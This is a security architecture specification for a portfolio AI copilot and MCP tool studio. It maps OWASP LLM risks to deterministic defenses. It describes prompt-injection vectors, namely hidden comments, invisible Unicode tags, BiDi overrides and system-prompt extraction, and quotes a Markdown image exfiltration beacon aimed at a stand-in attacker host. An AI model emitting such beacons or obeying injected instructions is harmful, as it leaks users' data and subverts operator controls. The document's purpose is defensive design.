# AI Security Architecture — Personal Developer OS

> **Dual Role:**  
> 1. Curriculum specification for the Release 3 **AI Agent & MCP Studio**.  
> 2. Mandatory non-negotiable security controls for any future **Phase 7+ Read-Only Portfolio AI Copilot**.  
>
> **Foundational Rule:** **Never rely on system prompt wording alone as a security boundary.** Enforce permissions, data isolation, schemas, and budgets deterministically outside the LLM.

---

## 1. OWASP Top 10 for LLM Applications (2025) Defense Matrix

| OWASP Risk | Attack Scenario | Deterministic Architectural Defense |
| --- | --- | --- |
| **LLM01: Prompt Injection (Direct & Indirect)** | Visitor tries instruction override; or hidden comments (`<!-- ... -->`), invisible Unicode tags (`U+E0000–U+E007F`), or BiDi overrides inside text hijack execution. | Live Copilot indexes *only* vetted build-time `src/data/verified/` records (zero web scraping or user doc ingestion); build script strips HTML comments, invisible Unicode tags, and BiDi chars; chunks sit inside escaped `<verified_source>` XML tags; stateless or HMAC-signed server turns (`max 3`, never trusting client-supplied `assistant` role messages). |
| **LLM02: Sensitive Info Disclosure** | Model tricked into dumping API keys, internal file paths, or other visitors' inquiries. | Zero secrets/PII ever placed in prompt or corpus; error messages return standardized public codes without stack traces; cache stores strictly post-validated public FAQ answers. |
| **LLM03: Supply Chain** | Compromised embedding model, vector package, or third-party MCP server binary. | Pinned `uv.lock` / `pnpm-lock.yaml`, OSV/Trivy scanning, pinned MCP binary hashes (no `npx -y` runtime pulls), and SHA-256 signed corpus manifests verified on FastAPI boot. |
| **LLM04: Data & Model Poisoning** | Unverified draft data or visitor feedback contaminates retrieval index. | Visitor inputs never write to the retrieval corpus; build-time Zod audit + SHA-256 manifest signatures reject unsigned or unverified chunks before boot. |
| **LLM05: Improper Output Handling** | LLM emits `<script>`, `javascript:` links, or Markdown `![leak](https://attacker.test/?d=...)` exfiltration beacons. | Short responses buffered and verified **before** SSE/DOM flush; Markdown renderer bans raw HTML and `<img>` elements; links allowed only to internal routes (`/projects/...`) or exact allowlisted portfolio URLs. |
| **LLM06: Excessive Agency** | Model invokes unauthorized tools, passes extra parameters, or chains state mutations. | Phase 7 Copilot uses a **single-pass deterministic RAG pipeline** (zero autonomous tool loop). Where Agent/MCP tools exist in studios or future extensions: frozen allowlist, Pydantic `extra="forbid"`, read-only default, and server-bound one-time `action_id` HITL confirmation before any mutation. |
| **LLM07: System Prompt Leakage** | Adversarial queries coerce model into repeating operational instructions. | No secrets or sensitive business rules live in system prompt; pre-flush validator screens output against system-prompt canary n-grams. |
| **LLM08: Vector & Embedding Weaknesses** | Unverified/private chunks or cross-tenant records bleed into retrieval results. | Mandatory DB/index **pre-filters** (`verification_status == 'verified' AND access_tier == 'public' AND tenant_id == ...`) run prior to similarity scoring; zero shared mutable visitor memory. |
| **LLM09: Misinformation / Hallucination** | Model cites real slug (`AssetFlow AI`) while inventing fake performance numbers or architectures. | Pre-flush validator verifies `cited_chunk_ids ⊆ retrieved_top_k_chunk_ids` and `(projectSlug, chunkId)` consistency; unanswerable queries below calibrated cosine similarity fail cleanly to structured refusal. |
| **LLM10: Unbounded Consumption (Model DoS)** | Burst traffic, early SSE client disconnects, or token loops exhaust API spend. | Trusted-proxy IP rate limiting + `/64` IPv6 bucketing, `<= 400` input chars, `<= 2,600` prompt tokens, `<= 350` output tokens, `<= 12s` timeout, immediate upstream LLM cancellation on `request.is_disconnected()`, and daily spend circuit breaker switching cleanly to local hybrid search. |

---

## 2. MCP (Model Context Protocol) Security Boundaries (Studio & Future Reference)

1. **Tool Description Pinning (Rug-Pull Defense):** Pin SHA-256 hashes of MCP server `tools/list` names, descriptions, and JSON schemas at deployment; fail closed on mismatch.
2. **Tool Response Sanitization:** Treat **all** MCP tool return payloads as untrusted data—validate against strict output schemas, cap byte size, strip control/Unicode-tag characters, and frame as untrusted data before returning to the model.
3. **Transport & Credential Isolation:** Require `stdio` subprocesses with scrubbed `env` (no broad host tokens) or `https://` Streamable HTTP with OAuth 2.1/mTLS, `Origin` DNS-rebinding checks, and SSRF IP blocklists; namespace tools (`server_id::tool`) to prevent cross-server shadowing.
4. **Host-Mediated HITL Consent:** Consequential tool calls pause and require explicit user approval bound to an immutable server-issued `action_id` + payload hash.
